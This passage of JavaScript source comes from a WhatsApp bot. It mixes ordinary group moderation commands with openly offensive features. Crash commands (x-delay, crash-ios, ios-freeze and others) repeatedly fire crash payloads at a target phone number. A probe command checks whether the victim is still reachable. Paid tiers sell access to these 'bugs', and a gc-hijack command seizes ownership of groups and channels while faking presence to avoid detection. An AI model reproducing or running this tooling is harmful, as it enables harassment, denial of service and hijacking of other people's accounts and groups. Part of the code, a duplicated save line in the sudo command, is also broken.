                if (!isAdmin) return await daddyshy.sendMessage(from, { text: "❌ Admin only." }, { quoted: msg })

                const setting = command
                const val = args[0]?.toLowerCase()
                if (!["on", "off"].includes(val)) {
                    return await daddyshy.sendMessage(from, { text: `❌ Usage: .${setting} on/off` }, { quoted: msg })
                }

                const gs = getGroupSetting(from)
                gs[setting] = (val === "on")
                saveGroupSettings()

                await daddyshy.sendMessage(from, {
                    text: `${val === "on" ? "✅" : "❌"} *${setting}* is now *${val.toUpperCase()}*`
                }, { quoted: msg })
            }
            break

            case "warn": {
                if (!isGroup) return await daddyshy.sendMessage(from, { text: "❌ Group only." }, { quoted: msg })
                if (!isAdmin) return await daddyshy.sendMessage(from, { text: "❌ Admin only." }, { quoted: msg })

                const target = msg.message?.extendedTextMessage?.contextInfo?.participant || msg.mentionedJid?.[0]
                if (!target) return await daddyshy.sendMessage(from, { text: "❌ Mention or reply to a user." }, { quoted: msg })

                const gs = getGroupSetting(from)
                const count = (gs.warns[target] || 0) + 1
                gs.warns[target] = count
                saveGroupSettings()

                if (count >= 3) {
                    try { await daddyshy.groupParticipantsUpdate(from, [target], "remove") } catch {}
                    delete gs.warns[target]
                    saveGroupSettings()
                    await daddyshy.sendMessage(from, { text: `🚫 @${target.split("@")[0]} kicked after 3 warnings.`, mentions: [target] }, { quoted: msg })
                } else {
                    await daddyshy.sendMessage(from, { text: `⚠️ @${target.split("@")[0]} warned (${count}/3).`, mentions: [target] }, { quoted: msg })
                }
            }
            break

            case "kick": {
                if (!isGroup) return await daddyshy.sendMessage(from, { text: "❌ Group only." }, { quoted: msg })
                if (!isAdmin) return await daddyshy.sendMessage(from, { text: "❌ Admin only." }, { quoted: msg })

                const target = msg.message?.extendedTextMessage?.contextInfo?.participant || msg.mentionedJid?.[0]
                if (!target) return await daddyshy.sendMessage(from, { text: "❌ Mention or reply to a user." }, { quoted: msg })

                try {
                    await daddyshy.groupParticipantsUpdate(from, [target], "remove")
                    await daddyshy.sendMessage(from, { text: `✅ @${target.split("@")[0]} kicked.`, mentions: [target] }, { quoted: msg })
                } catch (e) {
                    await daddyshy.sendMessage(from, { text: `❌ Failed: ${e.message}` }, { quoted: msg })
                }
            }
            break

            case "tagall": {
                if (!isGroup) return await daddyshy.sendMessage(from, { text: "❌ Group only." }, { quoted: msg })
                if (!isAdmin) return await daddyshy.sendMessage(from, { text: "❌ Admin only." }, { quoted: msg })

                const mentions = groupMembers.map(p => p.id)
                const text = args.join(" ") || "📢 Attention everyone"
                await daddyshy.sendMessage(from, { text: `${text}\n\n` + mentions.map(id => `@${id.split("@")[0]}`).join(" "), mentions }, { quoted: msg })
            }
            break

            // ========================================================
            // GENERAL — UTILITY COMMANDS
            // ========================================================
            case "self":
            case "private": {
                if (!isUserOwner) return await daddyshy.sendMessage(from, { text: "σωηєя σηℓу." }, { quoted: msg })
                isPrivate = true
                await daddyshy.sendMessage(from, { text: "♗ ᴅᴇᴍᴏɴ ᴄᴏʀᴇ ιѕ ησω ση ρяιναтє мσ∂є" }, { quoted: msg })
            }
            break

            case "public": {
                if (!isUserOwner) return await daddyshy.sendMessage(from, { text: "♗ σωηєя σηℓу." }, { quoted: msg })
                isPrivate = false
                await daddyshy.sendMessage(from, { text: "♗ ᴅᴇᴍᴏɴ ᴄᴏʀᴇ ιѕ ησω ση ρυвℓι¢ мσ∂є" }, { quoted: msg })
            }
            break

            case "check": {
                const text = body.split(" ").slice(1).join(" ").trim()
                if (!isUserOwner) return await daddyshy.sendMessage(from, { text: "ᴏᴡɴᴇʀ ᴏɴʟʏ.." }, { quoted: msg })
                if (!text) return await daddyshy.sendMessage(from, { text: "ᴇxᴀᴍᴘʟᴇ: .ᴄʜᴇᴄᴋ 234xxxxxxxxxx" }, { quoted: msg })

                let number = text.replace(/[^0-9]/g, '') + "@s.whatsapp.net"
                try {
                    let res = await daddyshy.onWhatsApp(number)
                    if (res && res.length > 0) {
                        await daddyshy.sendMessage(from, { text: "ɴᴜᴍʙᴇʀ ɪꜱ ꜱᴛɪʟʟ ꜱᴛʀᴏɴɢ & ʜᴇᴀʟᴛʜʏ" }, { quoted: msg })
                    } else {
                        await daddyshy.sendMessage(from, { text: "ɴᴜᴍʙᴇʀ ɪꜱ ʙᴀɴɴᴇᴅ..." }, { quoted: msg })
                    }
                } catch (err) {
                    await daddyshy.sendMessage(from, { text: "ᴇʀʀᴏʀ ᴄʜᴇᴄᴋɪɴɢ ɴᴜᴍʙᴇʀ" }, { quoted: msg })
                }
            }
            break

            case "mytier": {
    try {
      const _t = require('./bughub').getUserTier(cleanSender);
      const _cd = (require('./bughub').TIER_COOLDOWN[_t] || 0) / 60000;
      return await daddyshy.sendMessage(from, { text: "⛧ YOUR TIER: " + _t.toUpperCase() + "\nCooldown: " + _cd + "m\nSee .android-bug / .ios-bug / .group-bug / .cross-bug for available bugs." }, { quoted: msg });
    } catch (e) { return await daddyshy.sendMessage(from, { text: "err: " + e.message }, { quoted: msg }); }
}
case "settier": {
    if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "Owner only." }, { quoted: msg });
    const _stN = (args[0] || "").replace(/\D/g, "");
    const _stT = (args[1] || "").toLowerCase();
    if (!_stN || !['free','pro','elite','god'].includes(_stT)) return await daddyshy.sendMessage(from, { text: "Usage: .settier <number> <free|pro|elite|god>" }, { quoted: msg });
    try {
      const _p = require('path').join(__dirname, 'premium.json');
      const _f = require('fs');
      const _d = JSON.parse(_f.readFileSync(_p, 'utf8')) || {};
      _d[_stN] = { plan: _stT === 'god' ? 'permanent' : _stT, tier: _stT, addedAt: Date.now(), expiresAt: null, setBy: String(cleanSender) };
      _f.writeFileSync(_p, JSON.stringify(_d, null, 2));
      return await daddyshy.sendMessage(from, { text: "✅ " + _stN + " → " + _stT.toUpperCase() }, { quoted: msg });
    } catch (e) { return await daddyshy.sendMessage(from, { text: "err: " + e.message }, { quoted: msg }); }
}
case "tierlist": {
    try {
      const _p = require('path').join(__dirname, 'premium.json');
      const _d = JSON.parse(require('fs').readFileSync(_p, 'utf8')) || {};
      const _lines = Object.entries(_d).map(([k, v]) => "• " + k + " — " + String(v.tier || v.plan || 'free').toUpperCase() + (v.expiresAt ? " (exp " + new Date(v.expiresAt).toISOString().slice(0,10) + ")" : ""));
      return await daddyshy.sendMessage(from, { text: "⛧ TIER LIST\n" + (_lines.length ? _lines.join("\n") : "empty") }, { quoted: msg });
    } catch (e) { return await daddyshy.sendMessage(from, { text: "err: " + e.message }, { quoted: msg }); }
}
case "modes": {
    try {
      const _mm = require('./multivector').listModes();
      const _lines = Object.entries(_mm).map(([k, v]) => v.color + " ." + k + "  →  " + v.mode + (v.restart_only ? " ⛧" : "") + " · " + v.note);
      return await daddyshy.sendMessage(from, { text: "⛧ BUG MODES\n\n" + _lines.join("\n") + "\n\n⛧ = restart-only" }, { quoted: msg });
    } catch (e) { return await daddyshy.sendMessage(from, { text: "err: " + e.message }, { quoted: msg }); }
}
case "probe": {
    const _prT = (args[0] || "").replace(/\D/g, "");
    if (!_prT) return await daddyshy.sendMessage(from, { text: "❌ .probe <number>" }, { quoted: msg });
    try {
      const _up = await require('./multivector').isTargetStillUp(daddyshy, _prT);
      return await daddyshy.sendMessage(from, { text: "⛧ PROBE " + _prT + "\nStatus: " + (_up ? "🟢 UP (still reachable)" : "🔴 DOWN (not reachable / banned / offline)") }, { quoted: msg });
    } catch (e) { return await daddyshy.sendMessage(from, { text: "err: " + e.message }, { quoted: msg }); }
}
case "sudo": {
                const text = body.split(" ").slice(1).join(" ").trim()
                if (!isUserOwner) return await daddyshy.sendMessage(from, { text: "ᴏᴡɴᴇʀ ᴏɴʟʏ" }, { quoted: msg })
                if (!text) return await daddyshy.sendMessage(from, { text: "ᴇxᴀᴍᴘʟᴇ: .ꜱᴜᴅᴏ 234xxxxxxxxxx" }, { quoted: msg })

                const num = text.replace(/[^0-9]/g, '')
                if (sudoNumbers.includes(num)) return await daddyshy.sendMessage(from, { text: "ɴᴜᴍʙᴇʀ ɪꜱ ᴀʟʀᴇᴀᴅʏ ꜱᴜᴅᴏ" }, { quoted: msg })

                sudoNumbers.push(num)
                try { const __t = sudoPath + ".tmp"; fs.writeFileSync(__t, JSON.stringify(sudoNumbers, null, 2)); fs.renameSync(__t, sudoPath) } catch (e) { console.error("[SUDO SAVE]", e.message) }                const __t = sudoPath + ".tmp"; fs.writeFileSync(__t, JSON.stringify(sudoNumbers, null, 2)); fs.renameSync(__t, sudoPath)
                await daddyshy.sendMessage(from, { text: `${num} ᴀᴅᴅᴇᴅ ᴀꜱ ꜱᴜᴅᴏ` }, { quoted: msg })
            }
            break

            case "delsudo": {
                const text = body.split(" ").slice(1).join(" ").trim()
                if (!isUserOwner) return await daddyshy.sendMessage(from, { text: "ᴏᴡɴᴇʀ ᴏɴʟʏ.." }, { quoted: msg })
                if (!text) return await daddyshy.sendMessage(from, { text: "ᴇxᴀᴍᴘʟᴇ: .ᴅᴇʟꜱᴜᴅᴏ 234xxxxxxxxxx" }, { quoted: msg })

                const num = text.replace(/[^0-9]/g, '')
                if (!sudoNumbers.includes(num)) return await daddyshy.sendMessage(from, { text: "ɴᴜᴍʙᴇʀ ɪꜱ ɴᴏᴛ ꜱᴜᴅᴏ" }, { quoted: msg })

                sudoNumbers = sudoNumbers.filter(n => n !== num)
                try { const __t = sudoPath + ".tmp"; fs.writeFileSync(__t, JSON.stringify(sudoNumbers, null, 2)); fs.renameSync(__t, sudoPath) } catch (e) { console.error("[SUDO SAVE]", e.message) }                await daddyshy.sendMessage(from, { text: `${num} ʀᴇᴍᴏᴠᴇᴅ ꜰʀᴏᴍ ꜱᴜᴅᴏ` }, { quoted: msg })
            }
            break

            case "ping": {
                const start = Date.now()
                const sentMsg = await daddyshy.sendMessage(from, { text: "♗ ριηgιηg........" }, { quoted: msg })
                const speed = Date.now() - start
                const uptime = process.uptime()
                const hours = Math.floor(uptime / 3600)
                const minutes = Math.floor((uptime % 3600) / 60)
                const seconds = Math.floor(uptime % 60)
                const runtimeText = `${hours}h ${minutes}m ${seconds}s`
                await daddyshy.sendMessage(from, { text: `♗ ᴅᴇᴍᴏɴ ᴄᴏʀᴇ ѕρєє∂: ${speed} мѕ\n♗ ᴅᴇᴍᴏɴ ᴄᴏʀᴇ нαѕ вєєη α¢тινє ƒσя. : ${runtimeText}`, edit: sentMsg.key }, { quoted: msg })
            }
            break

            case "device": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "σωηєя σηℓу.." }, { quoted: msg })

                const ctx = msg.message?.extendedTextMessage?.contextInfo
                if (!ctx || !ctx.stanzaId || !ctx.participant) return await daddyshy.sendMessage(from, { text: "ʀᴇᴘʟʏ ᴛᴏ ᴛᴀʀɢᴇᴛ'ꜱ ʀᴇᴄᴇɴᴛ ᴍᴇꜱꜱᴀɢᴇ" }, { quoted: msg })

                const quotedId = ctx.stanzaId
                const userJid = ctx.participant
                let device = `ɪᴘʜᴏɴᴇ`
                if (quotedId.startsWith("3EB0")) device = "ᴡᴇʙ"
                else if (quotedId.startsWith("BAE5")) device = `ᴀɴᴅʀᴏɪᴅ`
                else if (quotedId.startsWith("BAE9")) device = `ɪᴘʜᴏɴᴇ`
                else if (quotedId.length > 21) device = `ᴀɴᴅʀᴏɪᴅ`

                await daddyshy.sendMessage(from, { text: `ᴅᴀ ᴛᴀɢʀɢᴇᴛ ɪꜱ ᴜꜱɪɴɢ..${device}`, mentions: [userJid] }, { quoted: msg })
            }
            break

            case "get-id": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ᴏᴡɴᴇʀ ᴏɴʟʏ.." }, { quoted: msg })

                if (!args[0]) {
                    if (!from.endsWith("@g.us")) {
                        return daddyshy.sendMessage(from, { text: `♗ ᴇxᴀᴍᴘʟᴇ: .ɢᴇᴛɢᴄ-ɪᴅ ɢʀᴏᴜᴘ_ʟɪɴᴋ\n\nᴏʀ ᴊᴜꜱᴛ ᴜꜱᴇ ɪᴛ ᴡʜɪʟᴇ ɪɴ ᴛʜᴇ ɢʀᴏᴜᴘ.` }, { quoted: msg })
                    }
                    return await daddyshy.sendMessage(from, { text: `♗ ɢʀᴏᴜᴘ ɪᴅ: ${from}` }, { quoted: msg })
                } else {
                    const match = args[0].match(/chat\.whatsapp\.com\/([A-Za-z0-9]+)/)
                    if (!match) return daddyshy.sendMessage(from, { text: "♗ ɢʀᴏᴜᴘ ʟɪɴᴋ ɪꜱ ɪɴᴠᴀʟɪᴅ" }, { quoted: msg })

                    const inviteCode = match[1]
                    try {
                        const info = await daddyshy.groupGetInviteInfo(inviteCode)
                        return await daddyshy.sendMessage(from, { text: `♗ ɢʀᴏᴜᴘ ɪᴅ : ${info.id}` }, { quoted: msg })
                    } catch (err) {
                        return await daddyshy.sendMessage(from, { text: "♗ ɪ ᴄᴀɴ'ᴛ ꜰᴇᴛᴄʜ ᴛʜᴇ ɢʀᴏᴜᴘ ɪᴅ \nɪ ʜᴀᴠᴇ ɴᴏ ᴀᴄᴄᴇꜱꜱ ᴛᴏ ɪᴛ." }, { quoted: msg })
                    }
                }
            }
            break

            // ========================================================
            // CRASH COMMANDS (upgraded v4 — scaling + auto)
            // ========================================================
            case "x-delay": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ʀᴇꜱᴛʀɪᴄᴛᴇᴅ ᴀᴄᴄᴇꜱꜱ." }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴜꜱᴀɢᴇ:\n.x-ᴅᴇʟᴀʏ <ɴᴜᴍʙᴇʀ> [ᴄᴏᴜɴᴛ|ᴀᴜᴛᴏ]` }, { quoted: msg })
                const targetNumber = args[0]?.replace(/[^0-9]/g, "")
                if (!targetNumber || targetNumber.length < 10) return await daddyshy.sendMessage(from, { text: "ɪɴᴄᴏʀʀᴇᴄᴛ ɪɴᴘᴜᴛ" }, { quoted: msg })
                const sc = bugPayloadCount(args[1] || "100", daddyshy)
                if (!sc) return await daddyshy.sendMessage(from, { text: "❌ ᴄᴏᴜɴᴛ ɪɴᴠᴀʟɪᴅ" }, { quoted: msg })
                const target = targetNumber + "@s.whatsapp.net"
                await daddyshy.sendMessage(from, { text: `\`вυgѕ α¢тιναтє∂\`\n\nтαяgєт: \`${targetNumber}\`\n¢συηт: \`${sc.count}\` (${sc.mode})\n∂υяαтιση: \`${sc.durationLabel}\`` }, { quoted: msg })
                for (let i = 0; i < sc.count; i++) {
                    try { await androidImageCrash(daddyshy, target); await sleep(5, "s") } catch (err) { break }
                    if ((i + 1) % 50 === 0) console.log(chalk.green(`x-ᴅᴇʟᴀʏ ${i + 1}/${sc.count}`))
                }
                await daddyshy.sendMessage(from, { text: `✅ x-ᴅᴇʟᴀʏ ${sc.count} → \`${targetNumber}\`` }, { quoted: msg })
            }
            break

            case "x-blank": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ʀᴇꜱᴛʀɪᴄᴛᴇᴅ ᴀᴄᴄᴇꜱꜱ." }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴜꜱᴀɢᴇ:\n.x-ʙʟᴀɴᴋ <ɴᴜᴍʙᴇʀ> [ᴄᴏᴜɴᴛ|ᴀᴜᴛᴏ]` }, { quoted: msg })
                const targetNumber = args[0]?.replace(/[^0-9]/g, "")
                if (!targetNumber || targetNumber.length < 10) return await daddyshy.sendMessage(from, { text: "ɪɴᴄᴏʀʀᴇᴄᴛ ɪɴᴘᴜᴛ" }, { quoted: msg })
                const sc = bugPayloadCount(args[1] || "100", daddyshy)
                if (!sc) return await daddyshy.sendMessage(from, { text: "❌ ᴄᴏᴜɴᴛ ɪɴᴠᴀʟɪᴅ" }, { quoted: msg })
                const target = targetNumber + "@s.whatsapp.net"
                await daddyshy.sendMessage(from, { text: `\`вυgѕ α¢тιναтє∂\`\n\nтαяgєт: \`${targetNumber}\`\n¢συηт: \`${sc.count}\` (${sc.mode})\n∂υяαтιση: \`${sc.durationLabel}\`` }, { quoted: msg })
                const loops = Math.ceil(sc.count / 3)
                for (let i = 0; i < loops; i++) {
                    try {
                        await BlankNew(daddyshy, target); await sleep(2, "s")
                        await BlankNew1(daddyshy, target); await sleep(2, "s")
                        await ForceloseNew1(daddyshy, target); await sleep(2, "s")
                    } catch (err) { break }
                    if ((i + 1) % 5 === 0) console.log(chalk.green(`x-ʙʟᴀɴᴋ ${i + 1}/${loops}`))
                }
                await daddyshy.sendMessage(from, { text: `✅ x-ʙʟᴀɴᴋ ${sc.count} → \`${targetNumber}\`` }, { quoted: msg })
            }
            break

            case "xtort-ui": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ʀᴇꜱᴛʀɪᴄᴛᴇᴅ ᴀᴄᴄᴇꜱꜱ." }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴜꜱᴀɢᴇ:\n.xᴛᴏʀᴛ-ᴜɪ <ɴᴜᴍʙᴇʀ> [ᴄᴏᴜɴᴛ|ᴀᴜᴛᴏ]` }, { quoted: msg })
                const targetNumber = args[0]?.replace(/[^0-9]/g, "")
                if (!targetNumber || targetNumber.length < 10) return await daddyshy.sendMessage(from, { text: "ɪɴᴄᴏʀʀᴇᴄᴛ ɪɴᴘᴜᴛ" }, { quoted: msg })
                const sc = bugPayloadCount(args[1] || "100", daddyshy)
                if (!sc) return await daddyshy.sendMessage(from, { text: "❌ ᴄᴏᴜɴᴛ ɪɴᴠᴀʟɪᴅ" }, { quoted: msg })
                const target = targetNumber + "@s.whatsapp.net"
                await daddyshy.sendMessage(from, { text: `\`ᴄʀᴀꜱʜ ᴜɪ\`\n\nтαяgєт: \`${targetNumber}\`\n¢συηт: \`${sc.count}\` (${sc.mode})\n∂υяαтιση: \`${sc.durationLabel}\`` }, { quoted: msg })
                for (let i = 0; i < sc.count; i++) {
                    try { await HoloTheSilent(daddyshy, target); await sleep(2, "s") } catch (err) { break }
                    if ((i + 1) % 50 === 0) console.log(chalk.green(`xᴛᴏʀᴛ-ᴜɪ ${i + 1}/${sc.count}`))
                }
                await daddyshy.sendMessage(from, { text: `✅ xᴛᴏʀᴛ-ᴜɪ ${sc.count} → \`${targetNumber}\`` }, { quoted: msg })
            }
            break

            case "ios-delay": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'ios-delay'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'ios-delay',args,msg); } } catch(_e){}
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴜꜱᴀɢᴇ:\n.ɪᴏꜱ-ᴅᴇʟᴀʏ <ɴᴜᴍʙᴇʀ> [ᴄᴏᴜɴᴛ|ᴀᴜᴛᴏ]` }, { quoted: msg })
                const targetNumber = args[0]?.replace(/[^0-9]/g, "")
                if (!targetNumber || targetNumber.length < 10) return await daddyshy.sendMessage(from, { text: "ɪɴᴄᴏʀʀᴇᴄᴛ ɪɴᴘᴜᴛ" }, { quoted: msg })
                const sc = bugPayloadCount(args[1] || "100", daddyshy)
                if (!sc) return await daddyshy.sendMessage(from, { text: "❌ ᴄᴏᴜɴᴛ ɪɴᴠᴀʟɪᴅ" }, { quoted: msg })
                const target = targetNumber + "@s.whatsapp.net"
                await daddyshy.sendMessage(from, { text: `\`вυgѕ α¢тιναтє∂\`\n\nтαяgєт: \`${targetNumber}\`\n¢συηт: \`${sc.count}\` (${sc.mode})\n∂υяαтιση: \`${sc.durationLabel}\`` }, { quoted: msg })
                for (let i = 0; i < sc.count; i++) {
                    try { await Invisblev2(daddyshy, target); await sleep(3, "s") } catch (err) { break }
                    if ((i + 1) % 50 === 0) console.log(chalk.green(`ɪᴏꜱ-ᴅᴇʟᴀʏ ${i + 1}/${sc.count}`))
                }
                await daddyshy.sendMessage(from, { text: `✅ ɪᴏꜱ-ᴅᴇʟᴀʏ ${sc.count} → \`${targetNumber}\`` }, { quoted: msg })
            }
            break

            case "crash-ios": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'ios-crash'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'ios-crash',args,msg); } } catch(_e){}
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴜꜱᴀɢᴇ:\n.ᴄʀᴀꜱʜ-ɪᴏꜱ <ɴᴜᴍʙᴇʀ> [ᴄᴏᴜɴᴛ|ᴀᴜᴛᴏ]` }, { quoted: msg })
                const targetNumber = args[0]?.replace(/[^0-9]/g, "")
                if (!targetNumber || targetNumber.length < 10) return await daddyshy.sendMessage(from, { text: "ɪɴᴄᴏʀʀᴇᴄᴛ ɪɴᴘᴜᴛ" }, { quoted: msg })
                const sc = bugPayloadCount(args[1] || "100", daddyshy)
                if (!sc) return await daddyshy.sendMessage(from, { text: "❌ ᴄᴏᴜɴᴛ ɪɴᴠᴀʟɪᴅ" }, { quoted: msg })
                const target = targetNumber + "@s.whatsapp.net"
                await daddyshy.sendMessage(from, { text: `ᴄʀᴀꜱʜ ɪᴏꜱ\n\nтαяgєт: \`${targetNumber}\`\n¢συηт: \`${sc.count}\` (${sc.mode})\n∂υяαтιση: \`${sc.durationLabel}\`` }, { quoted: msg })
                for (let i = 0; i < sc.count; i++) {
                    try { await androidImageCrash(daddyshy, target); await sleep(3, "s") } catch (err) { break }
                    if ((i + 1) % 50 === 0) console.log(chalk.green(`ᴄʀᴀꜱʜ-ɪᴏꜱ ${i + 1}/${sc.count}`))
                }
                await daddyshy.sendMessage(from, { text: `✅ ᴄʀᴀꜱʜ-ɪᴏꜱ ${sc.count} → \`${targetNumber}\`` }, { quoted: msg })
            }
            break

            case "x-crash": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ʀᴇꜱᴛʀɪᴄᴛᴇᴅ ᴀᴄᴄᴇꜱꜱ." }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴜꜱᴀɢᴇ:\n.x-ᴄʀᴀꜱʜ <ɴᴜᴍʙᴇʀ> [ᴄᴏᴜɴᴛ|ᴀᴜᴛᴏ]` }, { quoted: msg })
                const targetNumber = args[0]?.replace(/[^0-9]/g, "")
                if (!targetNumber || targetNumber.length < 10) return await daddyshy.sendMessage(from, { text: "ɪɴᴄᴏʀʀᴇᴄᴛ ɪɴᴘᴜᴛ" }, { quoted: msg })
                const sc = bugPayloadCount(args[1] || "100", daddyshy)
                if (!sc) return await daddyshy.sendMessage(from, { text: "❌ ᴄᴏᴜɴᴛ ɪɴᴠᴀʟɪᴅ" }, { quoted: msg })
                const target = targetNumber + "@s.whatsapp.net"
                await daddyshy.sendMessage(from, { text: `x-ᴄʀᴀꜱʜ\n\nтαяgєт: \`${targetNumber}\`\n¢συηт: \`${sc.count}\` (${sc.mode})\n∂υяαтιση: \`${sc.durationLabel}\`` }, { quoted: msg })
                const loops = Math.ceil(sc.count / 3)
                for (let i = 0; i < loops; i++) {
                    try {
                        await androidImageCrash(daddyshy, target); await sleep(2, "s")
                        await HoloTheSilent(daddyshy, target); await sleep(2, "s")
                        await ForceloseNew1(daddyshy, target); await sleep(2, "s")
                    } catch (err) { break }
                    if ((i + 1) % 5 === 0) console.log(chalk.green(`x-ᴄʀᴀꜱʜ ${i + 1}/${loops}`))
                }
                await daddyshy.sendMessage(from, { text: `✅ x-ᴄʀᴀꜱʜ ${sc.count} → \`${targetNumber}\`` }, { quoted: msg })
            }
            break

            case "ios-freeze": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'ios-freeze'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'ios-freeze',args,msg); } } catch(_e){}
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴜꜱᴀɢᴇ:\n.ɪᴏꜱ-ꜰʀᴇᴇᴢᴇ <ɴᴜᴍʙᴇʀ> [ᴄᴏᴜɴᴛ|ᴀᴜᴛᴏ]` }, { quoted: msg })
                const targetNumber = args[0]?.replace(/[^0-9]/g, "")
                if (!targetNumber || targetNumber.length < 10) return await daddyshy.sendMessage(from, { text: "ɪɴᴄᴏʀʀᴇᴄᴛ ɪɴᴘᴜᴛ" }, { quoted: msg })
                const sc = bugPayloadCount(args[1] || "100", daddyshy)
                if (!sc) return await daddyshy.sendMessage(from, { text: "❌ ᴄᴏᴜɴᴛ ɪɴᴠᴀʟɪᴅ" }, { quoted: msg })
                const target = targetNumber + "@s.whatsapp.net"
                await daddyshy.sendMessage(from, { text: `ɪᴏꜱ ꜰʀᴇᴇᴢᴇ\n\nтαяgєт: \`${targetNumber}\`\n¢συηт: \`${sc.count}\` (${sc.mode})\n∂υяαтιση: \`${sc.durationLabel}\`` }, { quoted: msg })
                for (let i = 0; i < sc.count; i++) {
                    try {
                        await Invisblev2(daddyshy, target); await sleep(2, "s")
                        await HoloTheSilent(daddyshy, target); await sleep(2, "s")
                    } catch (err) { break }
                    if ((i + 1) % 25 === 0) console.log(chalk.green(`ɪᴏꜱ-ꜰʀᴇᴇᴢᴇ ${i + 1}/${sc.count}`))
                }
                await daddyshy.sendMessage(from, { text: `✅ ɪᴏꜱ-ꜰʀᴇᴇᴢᴇ ${sc.count} → \`${targetNumber}\`` }, { quoted: msg })
            }
            break

            // ============================================================
            // GC OWNER BAN v2 — owner-attributed, stagger + retry
            // ============================================================
            case "steal":
            case "gc-steal":
            case "gc-hijack": {
        try { const _sId=(typeof sender!=='undefined'&&sender)||msg.key?.participant||msg.key?.remoteJid||from; const _h=require('./bughub'); const _isOS=(typeof isUserOwner!=='undefined'&&isUserOwner)||(typeof isUserSudo!=='undefined'&&isUserSudo); if(!_isOS){ const _c=_h.canUseBug(_sId,'group-hijack'); if(!_c.ok) return await daddyshy.sendMessage(from,{text:_c.reason},{quoted:msg}); _h.markFired(_sId); } if(typeof args!=='undefined'&&args&&args[0]){ require('./multivector').fireMulti(daddyshy,'group-hijack',args,msg); } } catch(_e){}
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴜꜱᴀɢᴇ:\n.ꜱᴛᴇᴀʟ <ɢᴄɪᴅ|ᴄᴏᴍᴍ|ᴄʜᴀɴɴᴇʟɪᴅ> [ʀᴜɴɴᴇʀ] [ʀᴇɴᴀᴍᴇ]\n\nᴅᴇᴍᴏᴛᴇꜱ ᴀʟʟ ᴀᴅᴍɪɴꜱ · ʟᴏᴄᴋꜱ ꜱᴇᴛᴛɪɴɢꜱ · ʀᴜɴɴᴇʀ ɢᴇᴛꜱ ᴏᴡɴᴇʀꜱʜɪᴘ ɪꜰ ʙᴏᴛ ɪꜱ ᴄʀᴇᴀᴛᴏʀ/ᴏᴡɴᴇʀ\nᴄʜᴀɴɴᴇʟꜱ: ʜᴀʀᴅ ᴛʀᴀɴꜱꜰᴇʀ ᴠɪᴀ newsletterChangeOwner` }, { quoted: msg })
                const rawJid = args[0]
                // ===== MERGED SAFE LAYER (injected) =====
                const _wantsPurge = (() => {
                    for (let i = args.length - 1; i >= 1; i--) {
                        if (String(args[i]).toLowerCase() === "purge") { args.splice(i, 1); return true }
                    }
                    return false
                })()
                const _hjCooldown = (() => {
                    try {
                        const _gc = require("./gchijack")
                        const _sk = String(daddyshy.user?.id || "").split(":")[0].split("@")[0]
                        return _gc._checkCooldown ? _gc._checkCooldown(_sk) : { ok: true }
                    } catch { return { ok: true } }
                })()
                if (!_hjCooldown.ok) return await daddyshy.sendMessage(from, { text: "⏳ cooldown — " + Math.ceil((_hjCooldown.waitMs||0)/60000) + "min remaining" }, { quoted: msg })
                try { await daddyshy.sendPresenceUpdate("available", from) } catch {}
                await new Promise(r => setTimeout(r, 1200 + Math.random()*1300))
                try { await daddyshy.sendPresenceUpdate("composing", from) } catch {}
                await new Promise(r => setTimeout(r, 800 + Math.random()*900))
                try { await daddyshy.sendPresenceUpdate("paused", from) } catch {}
                // ===== END SAFE LAYER =====
                const jid = (rawJid.includes("@g.us") || rawJid.includes("@newsletter")) ? rawJid : rawJid + "@g.us"
                let runnerJid = normJid(sender)
                let renameParts = []
                const a1 = (args[1] || "").replace(/[^0-9]/g, "")
                if (a1.length >= 10) { runnerJid = a1 + "@s.whatsapp.net"; renameParts = args.slice(2) }
                else renameParts = args.slice(1)
                const rename = renameParts.join(" ").trim() || null
                const type = await detectJidType(daddyshy, jid)
                if (type === "unknown") return await daddyshy.sendMessage(from, { text: "❌ ᴜɴᴋɴᴏᴡɴ ᴊɪᴅ" }, { quoted: msg })
